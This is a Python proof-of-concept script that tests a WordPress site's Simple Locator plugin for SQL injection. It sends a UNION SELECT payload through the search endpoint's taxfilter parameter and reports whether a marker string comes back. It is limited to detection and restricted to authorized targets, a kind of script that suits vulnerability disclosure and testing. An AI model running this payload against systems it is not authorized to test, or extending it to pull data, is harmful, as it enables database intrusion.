#!/usr/bin/env python3
"""Single-target, marker-only check for Simple Locator SQL injection.

Run this only on a WordPress instance you own or are authorized to test:
    python repro.py http://localhost:8000

This public adaptation of the source report's script does not enumerate hosts,
query WordPress users, or print database identifiers or response bodies.
"""

from __future__ import annotations

import argparse
import json
import urllib.error
import urllib.parse
import urllib.request


MARKER = "SL_SQLI_PROBE"
TIMEOUT = 10


def request_json(url: str) -> dict:
    request = urllib.request.Request(url, headers={"Accept": "application/json"})
    with urllib.request.urlopen(request, timeout=TIMEOUT) as response:
        data = response.read(262144)
    parsed = json.loads(data.decode("utf-8", "replace"))
    if not isinstance(parsed, dict):
        raise ValueError("The endpoint did not return a JSON object")
    return parsed


def search_endpoints(base: str) -> list[str]:
    base = base.rstrip("/")
    return [
        base + "/?rest_route=/simplelocator/v2/search/&",
        base + "/wp-json/simplelocator/v2/search/?",
    ]


def build_marker_payload(column_count: int) -> str:
    if column_count < 4 or column_count > 100:
        raise ValueError("Unexpected SQL result column count")
    columns = ["'%s'" % MARKER] + [str(n) for n in range(2, column_count + 1)]
    derived = " FROM (SELECT 'location' AS post_type,'publish' AS post_status) AS t"
    return "0) UNION SELECT " + ",".join(columns) + derived + " -- "


def marker_reflected(payload: dict) -> bool:
    for result in payload.get("results") or []:
        if isinstance(result, dict) and result.get("title") == MARKER:
            return True
    return False


def check(base: str, column_count: int) -> bool:
    for endpoint in search_endpoints(base):
        try:
            query = urllib.parse.urlencode(
                {"allow_empty_address": "true", "taxfilter[cat][0]": build_marker_payload(column_count)}
            )
            result = request_json(endpoint + query)
            if marker_reflected(result):
                return True
        except (urllib.error.URLError, json.JSONDecodeError, ValueError, KeyError):
            continue
    return False


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("base_url", help="Base URL of your authorized test installation")
    parser.add_argument("--columns", type=int, default=12,
                        help="Number of selected columns; 12 in the source report (default: 12)")
    args = parser.parse_args()
    url = urllib.parse.urlsplit(args.base_url)
    if url.scheme not in ("http", "https") or not url.netloc:
        parser.error("base_url must be a full http:// or https:// URL")
    if not 4 <= args.columns <= 100:
        parser.error("--columns must be between 4 and 100")
    print("Marker reflected: %s" % ("yes" if check(args.base_url, args.columns) else "no"))


if __name__ == "__main__":
    main()
